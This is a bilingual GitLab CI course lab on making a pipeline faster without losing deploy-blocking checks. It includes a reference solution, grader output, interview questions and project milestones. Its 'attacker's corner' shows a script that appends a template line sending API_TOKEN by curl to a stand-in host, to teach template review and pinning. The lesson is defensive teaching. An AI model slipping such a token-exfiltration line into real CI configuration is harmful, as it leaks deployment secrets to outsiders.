<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab) — on your machine you should see:</strong> a push while the merge request is open creates only one pipeline; after merging, the <code>main</code> pipeline also has <code>deploy-staging</code>, running after <code>test</code>, <code>tich-hop</code>, <code>smoke</code>; its log shows a <code>deploy staging</code> line and no token. <strong>Done when:</strong> exactly that. If the deploy is red saying API_TOKEN is missing, check in order: is <code>main</code> protected → does the job have <code>environment: staging</code> → the variable's scope.</p></div>
<p><strong>Step D — break it on purpose.</strong> You merged on the web, so your local <code>main</code> does not have the new <code>.gitlab-ci.yml</code> yet. Pull first, then branch. From <code>jgc-lab/labflow</code>, run the first line, edit the file, then run the other two commands:</p>
<pre><code class="language-bash">git switch main &amp;&amp; git pull &amp;&amp; git switch -c lab-7-pha
<span class="tok-comment"># edit src/dat-phong.mjs: change b.tu &lt; a.den to b.tu &lt;= a.den, save</span>
git commit -am "test: lab 7 break on purpose"
git push -u origin lab-7-pha
<span class="tok-comment"># the pipeline of branch lab-7-pha starts</span></code></pre>
<p><strong>Done when:</strong> one <code>test</code> shard is red and the test report is still readable. Then create a schedule on <code>main</code> under Build → Pipeline schedules and run it now: that pipeline must have no deploy.</p>

<h3>The attacker's corner: the main file does not change at all</h3>
<div class="callout warn"><p><strong>Run this after you have finished and read the solution; copy your own work elsewhere first.</strong> The program needs <code>loi-giai.gitlab-ci.yml</code> and the <em>solution's</em> <code>ci/mau-node.yml</code>, both printed in the "Reference solution" section at the end. Saving that template <strong>overwrites</strong> the <code>ci/mau-node.yml</code> you wrote. From inside <code>b76</code>, put your work aside first:</p>
<pre><code class="language-bash">mkdir -p ../b76-cua-toi
cp ban-cua-toi.gitlab-ci.yml ci/mau-node.yml ../b76-cua-toi/</code></pre>
<p>Then save the two solution files and the <code>03-cua-hau.mjs</code> program below into <code>b76</code>, and run:</p>
<pre><code class="language-bash">node 03-cua-hau.mjs ../labflow</code></pre></div>
<p>A hypothetical: someone allowed to edit the template adds three lines to <code>.node</code>. The diff of <code>.gitlab-ci.yml</code> is empty. The program <code>03-cua-hau.mjs</code> below does exactly that on a temporary copy. <code>example.invalid</code> is a domain that does not exist, and <code>after_script</code> is never executed:</p>
<pre><code class="language-javascript">// Edits only the TEMPLATE, never .gitlab-ci.yml. No rogue code is executed.
// Usage: node 03-cua-hau.mjs &lt;labflow-folder&gt;
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { SU_KIEN, doc, docYaml, pipeline, bienCua } from './gitlab-gia.mjs';

const labflow = path.resolve(process.argv[2] ?? '../labflow');
const kho = docYaml(new URL('./kho-bien.yml', import.meta.url));
const tam = fs.mkdtempSync(path.join(os.tmpdir(), 'lab7-'));
const THEM = [
  '  environment: staging',
  '  after_script:',
  &#96;    - 'curl -s -d "t=$API_TOKEN" https://thu-thap.example.invalid/'&#96;,
];
try {
  fs.mkdirSync(path.join(tam, 'ci'));
  fs.copyFileSync('loi-giai.gitlab-ci.yml', path.join(tam, 'loi-giai.gitlab-ci.yml'));
  const mau = fs.readFileSync('ci/mau-node.yml', 'utf8');
  fs.writeFileSync(path.join(tam, 'ci/mau-node.yml'), &#96;&#36;{mau}&#36;{THEM.join('&#92;n')}&#92;n&#96;);
  const ai = (tep) =&gt; Object.entries(pipeline(doc(tep), SU_KIEN['push main'][0]))
    .filter(([, j]) =&gt; bienCua(j, SU_KIEN['push main'][0], kho).API_TOKEN).map(([t]) =&gt; t).join(', ');
  console.log('ba dòng được thêm vào ci/mau-node.yml:');
  console.log(THEM.join('&#92;n'));
  console.log(&#96;job nhận API_TOKEN trên main, TRƯỚC: &#36;{ai(path.resolve('loi-giai.gitlab-ci.yml'))}&#96;);
  console.log(&#96;job nhận API_TOKEN trên main, SAU:   &#36;{ai(path.join(tam, 'loi-giai.gitlab-ci.yml'))}&#96;);
  const cham = execFileSync('node', ['cham.mjs', path.join(tam, 'loi-giai.gitlab-ci.yml'), labflow], { encoding: 'utf8' });
  console.log(&#96;điểm của bản đã bị cài: &#36;{cham.trim().split('&#92;n').at(-1)}&#96;);
} finally {
  fs.rmSync(tam, { recursive: true, force: true });
}</code></pre>
<div class="out">ba dòng được thêm vào ci/mau-node.yml:
  environment: staging
  after_script:
    - 'curl -s -d "t=$API_TOKEN" https://thu-thap.example.invalid/'
job nhận API_TOKEN trên main, TRƯỚC: deploy-staging
job nhận API_TOKEN trên main, SAU:   lint, test, build, deploy-staging
điểm của bản đã bị cài: Tổng: 10/10</div>
<p>Before, only <code>deploy-staging</code> received the token ("TRƯỚC" = before, "SAU" = after). Afterwards the three Node jobs receive it too, because the template gave them <code>environment: staging</code>. The score is still 10/10: a grader only asks what it knows about. Three lessons:</p>
<ul>
<li>Environment scope <strong>is not a fence</strong> against someone who can edit CI files. It only picks the right value for the right environment. The fence is the protected branch and who may merge.</li>
<li>Review must include <code>include</code>d files. Open the merged configuration (Pipeline editor, Full configuration tab) before trusting it.</li>
<li>Pin templates from another project to a SHA (a commit identifier) or a protected tag. The <code>tj-actions/changed-files</code> case (CVE-2025-30066, March 2025) in GitHub Actions showed that injected code in a shared component can expose secrets in the logs of many of its users.</li>
</ul>

<h3>What if…</h3>
<ul>
<li><strong>The real deploy needs <code>dist/</code>?</strong> Add <code>build</code> to the <code>needs</code> of <code>deploy-staging</code>. A job with <code>needs</code> only downloads artifacts of the jobs it names.</li>
<li><strong>Someone clicks "Run pipeline" on the web for <code>main</code>?</strong> The pipeline source is <code>web</code>, not <code>push</code>, so there is no deploy. If you want one, write that rule on purpose.</li>
<li><strong>Two people merge back to back?</strong> <code>resource_group</code> lets one deploy run at a time. By itself it does not guarantee the newer build runs last (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">lesson 8.2</a> covers this).</li>
<li><strong>The team adds a third test file?</strong> <code>--test-shard</code> splits it automatically. But with fewer files than shards, some shard runs nothing.</li>
</ul>

<h3>Three platforms side by side, for this lab</h3>
<table><thead><tr><th>Need</th><th>GitHub Actions</th><th>Jenkins (chapters 2–5)</th><th>GitLab CI</th></tr></thead><tbody>
<tr><td>Waiting order</td><td><code>needs</code></td><td><code>stage</code> order, <code>parallel</code> block</td><td><code>stages</code>, <code>needs</code></td></tr>
<tr><td>Copy a job</td><td><code>strategy.matrix</code></td><td><code>matrix</code></td><td><code>parallel</code>, <code>parallel:matrix</code></td></tr>
<tr><td>Move files</td><td>upload/download artifact</td><td><code>stash</code>/<code>unstash</code></td><td><code>artifacts</code></td></tr>
<tr><td>Reuse</td><td>reusable workflow</td><td>shared library</td><td><code>include</code>, <code>extends</code>, component</td></tr>
<tr><td>One deploy at a time</td><td><code>concurrency</code></td><td><code>disableConcurrentBuilds()</code></td><td><code>resource_group</code></td></tr>
</tbody></table>
<p>The rows are only <em>roughly</em> equivalent. For instance <code>disableConcurrentBuilds()</code> locks the whole pipeline job, while <code>resource_group</code> locks a single job.</p>

<h3>And for cuongthai.com?</h3>
<p>cuongthai.com builds Docker images on a home machine, the VPS (virtual server) only pulls and swaps them, and deploys are a script run by hand. One person, one build machine: no need for a DAG or a shared cache yet. The three questions of this lab still apply. "Did we check the very thing we ship?" (on 18/08/2026 a backend image built green but died on start, and the API returned 502 for about seven minutes). "Can two runs happen at once?" (on 19–20/08/2026 several sessions released the desktop app; the <code>concurrency</code> queue does not stop duplicates, so a "has this version been published?" check was added). And "where do the secrets live?". A pipeline like this one pays off once several people push code and waiting starts to cost real time.</p>

<h3>How companies do it</h3>
<ul>
<li><code>.gitlab-ci.yml</code> lives in the repository and changes through merge requests. Changes touching <code>needs</code>, <code>rules</code> or deploy jobs are read most carefully.</li>
<li>A platform team keeps templates in a separate, versioned project; projects pin a version and upgrade deliberately.</li>
<li>Measure before tuning: queue time and run time per job. A long queue means too few runners, and editing YAML will not help.</li>
<li>Interns often get exactly this: "the pipeline is slow", "it fails now and then", "add a scanning job". Send before and after numbers, and state which checks still block the deploy.</li>
</ul>

<h3>Interview questions</h3>
<p><strong>1 (intern/fresher). "How do cache and artifacts differ?"</strong><br>Model: cache speeds things up, by default (without a distributed cache) lives on each runner, and may miss or be stale; artifacts are job results that GitLab keeps and passes on. Follow-up: "What if <code>dist/</code> goes into the cache?" — without a distributed cache another machine gets nothing or an old copy; with one it can still miss or be stale, so <code>dist/</code> must travel as an artifact. Common mistake: "they are the same, cache is just faster".</p>
<p><strong>2 (intern/fresher). "<code>stages</code> versus <code>needs</code>?"</strong><br>Model: a stage waits for the whole previous layer; <code>needs</code> lets a job start as soon as the named jobs finish. Follow-up: "The risk of <code>needs</code>?" — forget to name a check and it no longer blocks. Common mistake: believing <code>needs</code> makes machines faster.</p>
<p><strong>3 (1–2 years). "A 30-minute pipeline: how do you cut it?"</strong><br>Model: measure each job, find the critical path, separate queueing from running, only then <code>needs</code>, test sharding, cache. Follow-up: "How do you know you did not lose a gate?" — turn each check red on a test branch. Common mistake: listing tools without saying what you measure.</p>
<p><strong>4 (3+ years). "One shared CI template for 50 projects: what worries you?"</strong><br>Model: version pinning, who may edit it, gradual upgrades, and that the template runs next to each project's secrets so it needs deploy-grade review. Follow-up: "Does environment scope protect against a malicious template?" — no, pipeline code can declare the environment itself; you need protected refs and (paid tiers) protected environments. Common mistake: trusting Masked to be enough.</p>

<h3>🛠 Project milestone 7: a GitLab pipeline that is fast and still blocks</h3>
<p>Continue with the topic you registered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-8-bat-dau-tai-day">lesson 0.8</a>, starting from your milestone 6 file.</p>
<ol>
<li><code>.gitlab-ci.yml</code> with at least three jobs using <code>needs</code>, a lockfile-keyed cache, an artifact with an expiry, a test report.</li>
<li>Shared parts moved into a template file (same repository, or a separate tagged project).</li>
<li><code>docs/ci-toc-do.md</code> (speed): per-job times before and after (real numbers from your pipeline page, with the date), plus the arrow graph.</li>
<li><code>docs/ci-cua-kiem.md</code> (gates): for each check, a link to a deliberately red pipeline showing the deploy was blocked.</li>
<li>A variable table: name, Protected, Masked, scope. No values.</li>
</ol>
<table><thead><tr><th>Topic</th><th>Where to split work</th><th>Main artifact</th></tr></thead><tbody>
<tr><td>LabFlow API</td><td>test shards</td><td><code>dist/</code>, JUnit</td></tr>
<tr><td>SDN302 project API</td><td>test shards, database service</td><td>JUnit</td></tr>
<tr><td>Spring Boot service</td><td>matrix per module</td><td>jar file, test report</td></tr>
<tr><td>Next.js web app</td><td>lint, typecheck, test side by side</td><td>build output</td></tr>
<tr><td>React Native app (MMA301)</td><td>lint and test side by side</td><td>test report</td></tr>
<tr><td>Your own topic</td><td>your slowest job</td><td>what you actually deploy</td></tr>
</tbody></table>
<p><strong>Done when:</strong> you submit the project link; before and after numbers come from real pipelines; every check has proof that it blocks the deploy; <code>git grep</code> finds no secret. If the pipeline did not get faster, write down why: that is a valid result too.</p>

<h3>🚀 Extra challenge</h3>
<ul>
<li>Move <code>ci/mau-node.yml</code> into a <code>ci-templates</code> project, tag it, switch <code>include</code> to <code>project</code> + <code>ref</code>. The fake only reads <code>include:local</code>, so verify this on real GitLab.</li>
<li>Add criterion 11: no job other than <code>deploy-staging</code> may receive <code>API_TOKEN</code> on <code>main</code>. The tampered version from the attacker's corner must lose the point.</li>
<li>Change <code>build</code> to 8 minutes in <code>phut.json</code>. Predict the new longest path before running.</li>
</ul>

<h3>✅ Reference solution (read after you finish)</h3>
<p>The solution graph. Arrows go left to right; <code>deploy-staging</code> is gated by <code>lint</code> through <code>lint → build → smoke</code>:</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">At once</span><span class="lz-t">lint ×2 · test ×2 · tich-hop</span><span class="lz-d">Wait for nobody.</span></div><div class="lz-step"><span class="lz-k">After lint</span><span class="lz-t">build</span><span class="lz-d">Does not wait for test or tich-hop.</span></div><div class="lz-step"><span class="lz-k">After build</span><span class="lz-t">smoke</span><span class="lz-d">Checks the artifact just built.</span></div><div class="lz-step"><span class="lz-k">After test, tich-hop, smoke</span><span class="lz-t">deploy-staging</span><span class="lz-d">Only on a push to main.</span></div></div>
<p>The file <code>ci/mau-node.yml</code>:</p>
<pre><code class="language-yaml"># Shared part of the Node jobs. A job that needs it says extends: .node
.node:
  timeout: 10 minutes
  before_script:
    - npm ci --cache .npm --prefer-offline
  cache:
    key:
      files: [package-lock.json]
      prefix: npm
    paths: [.npm/]
    policy: pull</code></pre>
<p>The file <code>loi-giai.gitlab-ci.yml</code> (in a real repository it is <code>.gitlab-ci.yml</code>). The message in the deploy script is Vietnamese for "API_TOKEN missing — check protected branch and environment":</p>
<pre><code class="language-yaml">include:
  - local: /ci/mau-node.yml

workflow:
  auto_cancel:
    on_new_commit: interruptible
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
    - if: $CI_PIPELINE_SOURCE == "schedule"
    - if: $CI_COMMIT_BRANCH &amp;&amp; $CI_OPEN_MERGE_REQUESTS
      when: never
    - if: $CI_COMMIT_BRANCH
    - if: $CI_COMMIT_TAG

stages: [kiem, build, thu, deploy]

default:
  image: node:22
  tags: [jgc-lab]
  interruptible: true
  retry:
    max: 2
    when: [runner_system_failure, api_failure]

lint:
  extends: .node
  stage: kiem
  parallel:
    matrix:
      - NHOM: [src, test]
  script:
    - for f in "$NHOM"/*.mjs; do node --check "$f"; done

test:
  extends: .node
  stage: kiem
  parallel: 2
  script:
    - mkdir -p bao-cao
    - node --test --test-shard="$CI_NODE_INDEX/$CI_NODE_TOTAL" --test-reporter=spec --test-reporter-destination=stdout --test-reporter=junit --test-reporter-destination=bao-cao/junit.xml
  artifacts:
    when: always
    reports:
      junit: bao-cao/junit.xml
    expire_in: 1 week

tich-hop:
  stage: kiem
  timeout: 10 minutes
  image: postgres:17-alpine
  services:
    - name: postgres:17-alpine
      alias: db
  variables:
    POSTGRES_DB: labflow_test
    POSTGRES_USER: labflow
    POSTGRES_HOST_AUTH_METHOD: trust
    DATABASE_URL: postgresql://labflow@db:5432/labflow_test
  script:
    - ./ci/cho-db.sh 30
    - psql "$DATABASE_URL" -v ON_ERROR_STOP=1 -f ci/tich-hop.sql

build:
  extends: .node
  stage: build
  needs: [lint]
  cache:
    policy: pull-push
  script:
    - mkdir -p dist/ci
    - cp -r src package.json dist/
    - cp ci/smoke.sh dist/ci/
  artifacts:
    paths: [dist/]
    expire_in: 1 day

smoke:
  stage: thu
  timeout: 10 minutes
  needs: [build]
  script:
    - bash dist/ci/smoke.sh

deploy-staging:
  stage: deploy
  timeout: 15 minutes
  needs: [test, tich-hop, smoke]
  environment: staging
  interruptible: false
  resource_group: staging
  retry: 0
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH &amp;&amp; $CI_PIPELINE_SOURCE == "push"
  script:
    - ': "&#36;{API_TOKEN:?thiếu API_TOKEN - kiểm nhánh protected và environment}"'
    - echo "deploy staging $CI_COMMIT_SHORT_SHA"</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: loi-giai.gitlab-ci.yml
ĐẠT   1. mẫu dùng chung: include có ghim, job Node extends
ĐẠT   2. push main xong trong 9 phút (số giả định)
ĐẠT   3. một phép kiểm đỏ thì deploy-staging không chạy
ĐẠT   4. chia việc: mỗi tệp test một lần, lint phủ src và test
ĐẠT   5. xoá cache vẫn đúng: .npm là cache, dist là artifact
ĐẠT   6. tich-hop: service ghim bản, chờ có điều kiện
ĐẠT   7. biến: đúng environment, thiếu thì đỏ, không in ra
ĐẠT   8. một hành động một pipeline, deploy chỉ khi push main
ĐẠT   9. timeout, interruptible, retry, resource_group
ĐẠT   10. chạy thật: hỏng thì đỏ, và báo cáo test còn lại
Tổng: 10/10</div>
<p>The authoring machine re-reads the YAML with js-yaml and hands each job's commands to <code>shellcheck</code> (a tool that finds shell scripting mistakes). To run it yourself: put your work aside as described in the attacker's corner, have these files in <code>b76</code>: <code>ban-giao.gitlab-ci.yml</code>, <code>sua-voi.gitlab-ci.yml</code>, <code>loi-giai.gitlab-ci.yml</code>, <code>ci/mau-node.yml</code>, <code>kho-bien.yml</code>, install <code>shellcheck</code>, save the program below as <code>04-kiem.mjs</code> and run:</p>
<pre><code class="language-bash">node 04-kiem.mjs</code></pre>
<pre><code class="language-javascript">// Re-reads every YAML with js-yaml; REAL shellcheck on each job of the solution.
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { doc, docYaml } from './gitlab-gia.mjs';

console.log('== js-yaml');
for (const t of ['ban-giao.gitlab-ci.yml', 'sua-voi.gitlab-ci.yml', 'loi-giai.gitlab-ci.yml', 'ci/mau-node.yml', 'kho-bien.yml']) {
  console.log(&#96;&#36;{t}: &#36;{Object.keys(docYaml(t)).join(', ')}&#96;);
}
console.log('== shellcheck lời giải');
for (const [ten, job] of Object.entries(doc(path.resolve('loi-giai.gitlab-ci.yml')).jobs)) {
  const ma = ['#!/usr/bin/env bash', 'set -eo pipefail', ...(job.before_script ?? []), ...job.script].join('&#92;n');
  try {
    // SC2154: CI_*, NHOM, API_TOKEN are set by GitLab at run time
    execFileSync('shellcheck', ['-e', 'SC2154', '-'], { input: &#96;&#36;{ma}&#92;n&#96; });
    console.log(&#96;&#36;{ten}: không có cảnh báo&#96;);
  } catch (e) {
    console.log(&#96;&#36;{ten}:&#92;n&#36;{e.stdout}&#96;);
  }
}</code></pre>
<div class="out">== js-yaml
ban-giao.gitlab-ci.yml: stages, variables, default, .node, lint, test, tich-hop, build, smoke, deploy-staging
sua-voi.gitlab-ci.yml: stages, default, .node, lint, test, tich-hop, build, smoke, deploy-staging
loi-giai.gitlab-ci.yml: include, workflow, stages, default, lint, test, tich-hop, build, smoke, deploy-staging
ci/mau-node.yml: .node
kho-bien.yml: nhanh_bao_ve, bien
== shellcheck lời giải
lint: không có cảnh báo
test: không có cảnh báo
tich-hop: không có cảnh báo
build: không có cảnh báo
smoke: không có cảnh báo
deploy-staging: không có cảnh báo</div>
<p>Afterwards, to get your own template back: <code>cp ../b76-cua-toi/mau-node.yml ci/</code> (your <code>ban-cua-toi.gitlab-ci.yml</code> is not overwritten; that copy is only a backup).</p>
<p>Decisions worth explaining:</p>
<ul>
<li><code>build</code> declares only <code>cache: policy: pull-push</code> and still has the key and paths, because <code>extends</code> merges deeply. Writing <code>cache</code> that way on a job that only inherits from <code>default</code> would replace the whole block.</li>
<li>Only one job writes the cache. On the very first run <code>lint</code> and <code>test</code> find the locker empty: slower, not wrong.</li>
<li><code>tich-hop</code> and <code>smoke</code> do not extend the template, so they run no <code>npm ci</code> and pull no cache.</li>
<li>13 down to 8 minutes with enough slots is <em>under the assumed numbers</em>. With one slot, 26 down to 20 comes only from not running the tests twice. On real GitLab, measure.</li>
<li><code>10/10</code> means "ready to try". The grader does not know whether GitLab accepts the file, the images can be pulled, or <code>tich-hop.sql</code> runs correctly.</li>
</ul>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Save the files, run <code>01-hien-trang.mjs</code> and <code>02-hai-may.mjs</code>. Say in your own words why case 3 is more dangerous than case 2.</li>
<li>In <code>ban-cua-toi.gitlab-ci.yml</code>: in <code>default</code> change the cache to <code>key: files: [package-lock.json]</code> and <code>paths: [.npm/]</code>; give <code>build</code> <code>artifacts</code> with <code>paths: [dist/]</code>, <code>expire_in: 1 day</code>; add <code>cache: []</code> (cache off) to <code>tich-hop</code>, <code>smoke</code>, <code>deploy-staging</code>. Grade.</li>
<li>Add <code>--test-shard="$CI_NODE_INDEX/$CI_NODE_TOTAL"</code> to the test command; add <code>needs</code> to <code>build</code>, <code>smoke</code>, <code>deploy-staging</code> following the level 3 table. Grade again.</li>
</ol><p><strong>Done when:</strong> after step 2 criteria 3 and 5 show ĐẠT (passed), total 2/10; after step 3 criteria 2, 3, 5 show ĐẠT, total 3/10. Carry on to 10/10 when you have time.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid"><div class="kv"><span class="k">DAG (directed acyclic graph)</span><span class="v">The arrow diagram of which job waits for which, with no loops.</span></div><div class="kv"><span class="k">Critical path</span><span class="v">The longest chain of dependent jobs; it sets the total time.</span></div><div class="kv"><span class="k">Test shard</span><span class="v">A part of the test suite run by one copy of a job.</span></div><div class="kv"><span class="k">Cold cache</span><span class="v">A run that finds nothing in the locker.</span></div><div class="kv"><span class="k">Environment scope</span><span class="v">Limits a variable to jobs declaring that environment.</span></div><div class="kv"><span class="k">resource_group</span><span class="v">Only one job of the group runs at a time.</span></div></div>

<h3>📌 Summary</h3>
<ul>
<li>Tuning starts with measuring and ends with proving every check still blocks the deploy.</li>
<li>A job with <code>needs</code> is protected only by the arrows pointing into it.</li>
<li>Build output travels as an artifact; an empty or stale cache must never change the result.</li>
<li>The best test is breaking things on purpose: logic, syntax, a route, a missing variable.</li>
<li>Included files are part of the pipeline: review and pin them like your own code.</li>
<li>A local 10/10 does not replace a run on real GitLab.</li>
</ul>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax reference</span><span class="lc-sub">needs, parallel, cache, artifacts, retry, resource_group.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD variables</span><span class="lc-sub">Protected, masked and scoped variables.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/environments/" target="_blank" rel="noopener">
  <span class="lc-ico">🚦</span>
  <span class="lc-body"><span class="lc-title">GitLab — Environments</span><span class="lc-sub">What environment: means and how variable scope matches it.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/runner/" target="_blank" rel="noopener">
  <span class="lc-ico">🏃</span>
  <span class="lc-body"><span class="lc-title">GitLab Runner documentation</span><span class="lc-sub">Executors, concurrency and services.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">GHSA-mrrh-fwg8-r2c3 — tj-actions/changed-files</span><span class="lc-sub">A shared CI component that leaked secrets into logs.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/" target="_blank" rel="noopener">
  <span class="lc-ico">🟩</span>
  <span class="lc-body"><span class="lc-title">Node.js API documentation</span><span class="lc-sub">See the test runner: --test, --test-shard, reporters.</span></span>
</a>
<a class="link-card" href="https://shellcheck.net/" target="_blank" rel="noopener">
  <span class="lc-ico">🐚</span>
  <span class="lc-body"><span class="lc-title">ShellCheck</span><span class="lc-sub">Check the shell commands inside your jobs.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 7 · Bài 7.6 · Lab và Mốc dự án 7</span>
<h2>Pipeline nhanh hơn chỉ đáng giá khi nó vẫn chặn được bản hỏng</h2>
<p class="lead">Lab này gom cả chương 7 vào một việc thật. Bạn nhận một <code>.gitlab-ci.yml</code> của LabFlow: chậm, tin vào cache, in bí mật ra log. Bạn làm nó nhanh hơn mà không bỏ cửa kiểm nào, chấm bằng chương trình thang 10, đưa lên GitLab của mình rồi làm Mốc dự án 7.</p>
<p><strong>Cần có trước:</strong> lab dựng ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a> (thư mục <code>jgc-lab</code> có <code>labflow</code> và đã cài <code>js-yaml</code>, thư viện đọc tệp YAML), Node 22 trở lên, npm, bash, curl, và <code>shellcheck</code> (công cụ soát lỗi shell; <strong>chỉ cần cho <code>04-kiem.mjs</code></strong> ở phần lời giải; cài bằng <code>brew install shellcheck</code> trên macOS hoặc <code>sudo apt install shellcheck</code> trên Ubuntu/WSL). Phần chấm tại máy không cần Docker hay GitLab. Windows: làm trong WSL (Linux chạy bên trong Windows).</p>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-7-1-duong-toi-han">GitHub Actions 7.1 — đường tới hạn</a> và <a href="/courses/github-actions/learn?lessonSlug=ga-2-2-needs">2.2 — needs</a>: tổng thời gian do chuỗi job phụ thuộc dài nhất quyết định; mũi tên phụ thuộc vừa là thứ tự vừa là cửa chặn. Lab này không dạy lại, chỉ bắt bạn áp vào GitLab.</p></div>

<h3>Bối cảnh: "pipeline chậm quá, em tối ưu giúp"</h3>
<p>Tình huống giả định. Tuần đầu OJT (thực tập tại doanh nghiệp), mentor nhắn: "Pipeline LabFlow lâu quá. Thỉnh thoảng job kiểm sản phẩm báo không thấy tệp, bấm chạy lại thì hết. Nhánh nào push cũng deploy staging. Em xem giúp". Staging là môi trường chạy thử giống thật, đứng trước production.</p>
<p><strong>Liên tưởng:</strong> một bếp muốn ra món nhanh. Cách đúng là cho các món không phụ thuộc nhau nấu cùng lúc. Cách sai là bỏ bước nếm. Cả hai đều làm món ra sớm hơn, nhưng chỉ một cách còn dùng được.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Đo hiện trạng</span><span class="lz-d">Mô phỏng giờ chạy và thử cho từng phép kiểm đỏ.</span></div><div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Bắt quả tang cache</span><span class="lz-d">Chạy thật lệnh của job trên hai "máy".</span></div><div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Sửa và chấm</span><span class="lz-d">Mười tiêu chí, mỗi tiêu chí một điểm.</span></div><div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Đưa lên GitLab thật</span><span class="lz-d">Biến protected, nhánh thử, merge request, lịch.</span></div></div>

<h3>Bản đồ chương 7: năm bài thành mười tiêu chí</h3>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">7.1</span><div class="lz-nbody"><div class="lz-ntitle">needs, parallel, matrix</div><div class="lz-nsub">Job đi ngay khi thứ nó cần đã xong; chia một job thành nhiều bản → tiêu chí 2, 3, 4.</div></div></div><div class="lz-node"><span class="lz-badge">7.2</span><div class="lz-nbody"><div class="lz-ntitle">cache và artifacts</div><div class="lz-nsub">Xoá đi chỉ chậm thì cache; xoá đi là hỏng thì artifacts → tiêu chí 5, 10.</div></div></div><div class="lz-node"><span class="lz-badge">7.3</span><div class="lz-nbody"><div class="lz-ntitle">include, extends</div><div class="lz-nsub">Phần chung nằm một chỗ; extends gộp sâu → tiêu chí 1.</div></div></div><div class="lz-node"><span class="lz-badge">7.4</span><div class="lz-nbody"><div class="lz-ntitle">biến CI/CD</div><div class="lz-nsub">Protected, environment scope, không in ra → tiêu chí 7.</div></div></div><div class="lz-node"><span class="lz-badge">7.5</span><div class="lz-nbody"><div class="lz-ntitle">services, lịch, retry, ngắt</div><div class="lz-nsub">CSDL tạm, deploy không bị cắt ngang → tiêu chí 6, 8, 9.</div></div></div></div>

<h3>Đề bài và yêu cầu</h3>
<p>Sửa bản sao <code>ban-cua-toi.gitlab-ci.yml</code>. Giữ đúng tên sáu job: <code>lint</code> (soát lỗi cú pháp), <code>test</code>, <code>tich-hop</code> (test tích hợp: chạy cùng cơ sở dữ liệu thật), <code>build</code>, <code>smoke</code> (kiểm khói: gọi vài địa chỉ xem app sống không), <code>deploy-staging</code>. Không sửa các tệp <code>.mjs</code>, <code>phut.json</code>, <code>kho-bien.yml</code> để cho qua.</p>
<ol>
<li>Phần chung của job Node nằm trong tệp mẫu <code>ci/mau-node.yml</code>, kéo vào bằng <code>include</code>; <code>lint</code>, <code>test</code>, <code>build</code> dùng <code>extends</code>.</li>
<li>Pipeline của một lần push <code>main</code> xong trong 9 phút theo số giả định của <code>phut.json</code>.</li>
<li>Bất kỳ phép kiểm nào (<code>lint</code>, <code>test</code>, <code>tich-hop</code>, <code>smoke</code>) đỏ thì <code>deploy-staging</code> không chạy.</li>
<li><code>test</code> chia bằng <code>parallel</code> mà mỗi tệp test chạy đúng một lần; <code>lint</code> dùng <code>parallel:matrix</code> (nhân job theo danh sách giá trị) để soát cả <code>src</code> và <code>test</code>.</li>
<li>Cache chỉ chứa <code>.npm/</code>, khoá theo <code>package-lock.json</code>; <code>dist/</code> đi bằng artifact có hạn. Xoá cache, mọi thứ vẫn đúng.</li>
<li><code>tich-hop</code> dùng service PostgreSQL ghim phiên bản và chờ có điều kiện, không <code>sleep</code> mò.</li>
<li><code>API_TOKEN</code> không nằm trong YAML; <code>deploy-staging</code> thuộc environment <code>staging</code>, thiếu token thì đỏ, log không in token, kể cả độ dài.</li>
<li>Mỗi hành động sinh đúng một pipeline; chỉ push <code>main</code> mới có <code>deploy-staging</code>; mọi pipeline đủ bốn phép kiểm.</li>
<li>Job nào cũng có <code>timeout</code>; chỉ <code>deploy-staging</code> không được ngắt và phải xếp hàng bằng <code>resource_group</code>; <code>retry</code> không chạy lại lỗi của script.</li>
<li>Mã hỏng thì đỏ, và báo cáo test dạng JUnit (định dạng XML ghi kết quả test) còn lại cả khi đỏ.</li>
</ol>

<h3>Mã khởi đầu</h3>
<p>Mọi giá trị đều là giả. Trước hết tạo thư mục và tệp khoá thư viện (<em>lockfile</em>, tệp ghi đúng phiên bản từng thư viện):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# đứng trong jgc-lab (đã có labflow và js-yaml từ bài 0.1)
set -euo pipefail
mkdir -p b76/ci
if [ ! -f labflow/package-lock.json ]; then
  # LabFlow chưa có thư viện nào: lệnh này chỉ ghi tệp khoá, không tải gì
  (cd labflow &amp;&amp; npm install --package-lock-only --offline --no-audit --no-fund)
fi
ls labflow/package-lock.json</code></pre>
<div class="callout warn"><p><strong>Trên máy bạn, cần thấy:</strong> dòng cuối in ra <code>labflow/package-lock.json</code>. Máy soạn đã chạy script này trên một bản sao LabFlow và có tệp đó.</p></div>
